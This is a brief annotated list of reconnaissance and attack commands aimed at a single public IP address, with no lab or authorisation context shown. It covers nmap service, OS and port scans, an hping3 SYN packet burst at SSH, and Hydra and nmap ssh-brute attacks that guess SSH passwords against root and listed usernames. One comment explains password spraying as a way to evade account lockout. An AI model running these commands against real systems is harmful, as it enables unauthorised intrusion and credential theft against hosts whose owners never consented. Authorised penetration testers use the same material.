sudo nmap -sV -O -p 22,80,443,3389 -T4 4.246.80.4
# -sV: Version detection.
# -O: OS detection.
# -p 22,80,443,3389: Scans specific ports.
# -T4: Aggressive timing template (speeds up the scan).

sudo hping3 -S -p 22 -c 50 -i u1000 4.246.80.4
# -S: Sets the SYN flag.
# -p 22: Targets the SSH port.
# -c 50: Sends exactly 50 packets.
# -i u1000: Waits 1000 microseconds (1 millisecond) between packets.

hydra -l root -P /usr/share/wordlists/fasttrack.txt ssh://4.246.80.4
# -l root: Targets the specific user "root".
# -P: Specifies the password dictionary file.

hydra -L /usr/share/wordlists/metasploit/unix_users.txt -p Password123! ssh://4.246.80.4
# -L: Specifies the username dictionary file.
# -p Password123!: Uses a common password for all attempts.
# Spraying attack: Tries multiple usernames with a single password to avoid account lockout.

sudo nmap -F -T4 -Pn 4.246.80.4
# -F: Fast scan
# -T4: Aggressive timing template.
# -Pn: Treats all hosts as online (skips host discovery).

sudo nmap -sV --top-ports 10 -T4 -Pn 4.246.80.4
# -sV: Version detection.
# --top-ports 10: Scans the top 10 most common ports.
# -T4: Aggressive timing template.
# -Pn: Treats all hosts as online (skips host discovery).

sudo nmap -p 22 --script ssh-brute --script-args userdb=/usr/share/wordlists/metasploit/unix_users.txt,passdb=/usr/share/wordlists/fasttrack.txt -T4 4.246.80.4
# -p 22: Targets the SSH port.
# --script ssh-brute: Uses the SSH brute-force script.
# --script-args: Provides arguments for the script (user and password dictionaries).
